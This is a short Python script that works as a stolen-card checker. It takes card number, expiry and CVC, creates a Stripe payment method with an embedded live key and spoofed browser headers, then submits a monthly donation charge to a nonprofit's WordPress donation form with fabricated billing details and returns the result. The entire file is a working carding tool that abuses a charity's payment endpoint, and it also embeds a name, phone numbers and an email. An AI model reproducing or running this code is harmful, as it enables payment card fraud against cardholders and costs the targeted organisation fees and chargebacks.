import requests,re
import random
def Tele(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	}
	
	data = f'type=card&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA&pasted_fields=number&payment_user_agent=stripe.js%2F328730e3ee%3B+stripe-js-v3%2F328730e3ee%3B+card-element&key=pk_live_51ImsEfJNItPHf13dO6uJOlKF6sKjnrHHEGhTFlrH6OeJscyZ1tVPZ4aDbBUl9dDbDpoAGx2ph3cTY1UOvZim0lwe00APDN2NYM'
	
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	headers = {
	    'authority': 'pmdk.org',
	    'accept': 'application/json, text/javascript, */*; q=0.01',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'origin': 'https://pmdk.org',
	    'referer': 'https://pmdk.org/become-our-patreon/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'x-requested-with': 'XMLHttpRequest',
	}
	
	data = {
	    'action': 'wp_full_stripe_inline_donation_charge',
	    'wpfs-form-name': 'We_Care',
	    'wpfs-form-get-parameters': '%7B%7D',
	    'wpfs-custom-amount': '12.00',
	    'wpfs-donation-frequency': 'monthly',
	    'wpfs-custom-input[]': [
	        'Waiyan',
	        '09676137398',
	        '7614486818',
	    ],
	    'wpfs-billing-name': 'Waiyan',
	    'wpfs-billing-address-line-1': '7246 Royal Ln',
	    'wpfs-billing-address-line-2': '',
	    'wpfs-billing-address-city': 'Bellevue',
	    'wpfs-billing-address-state': 'Florida',
	    'wpfs-billing-address-zip': '10627',
	    'wpfs-billing-address-country': 'US',
	    'wpfs-card-holder-email': 'waiyan965420@gmail.com',
	    'wpfs-card-holder-name': 'Waiyan',
	    'wpfs-custom-amount-index': '0',
	    'wpfs-stripe-payment-method-id': f'{pm}',
	}
	
	response = requests.post('https://pmdk.org/wp-admin/admin-ajax.php', headers=headers, data=data)
	
	result = response.json()['message']
	
	return result
